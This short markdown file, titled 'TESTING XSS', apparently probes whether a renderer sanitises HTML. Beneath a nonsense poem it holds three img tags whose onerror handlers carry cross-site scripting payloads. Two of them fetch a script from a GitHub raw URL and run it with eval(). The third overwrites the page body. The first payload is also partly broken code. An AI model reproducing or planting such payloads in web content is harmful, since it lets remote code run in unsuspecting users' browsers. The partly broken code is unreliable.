# TESTING XSS
> sigh lets try this
``
Since Ancient times land immortal passed with the wind. 
Today three kings returns to eternal slumber. Who wouldn't experience failure.
Verdict sun died regreatfuly. Start over again, Proclaim one self as king. 
Flying away today.
Becomming an Immoratal and whipping the Phoenix on another day.
``


using html image tag for loading js



<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="var gl = null; fetch('https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js').then(res=> res.text()).then(function (data) {const dp = new DOMParser(); const parsed= dp.parseFromString(html, 'text/html'); const el = parsed.getElementById('read-only-cursor-text-area'); eval(el.value); gl=el.value; /* or this way*/ const id = 'read-only-cursor-text-area'; const codeEl = data.getElementById(id); eval(codeEl.value); return;}).catch(err=> console.error(err)); "
  />


<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="fetch('https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js').then(res=> res.text()).then(data=> eval(data)).catch(err=> console.error(err));"/>


<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="document.body.innerHTML='idk what am i doing anymore.'"/>
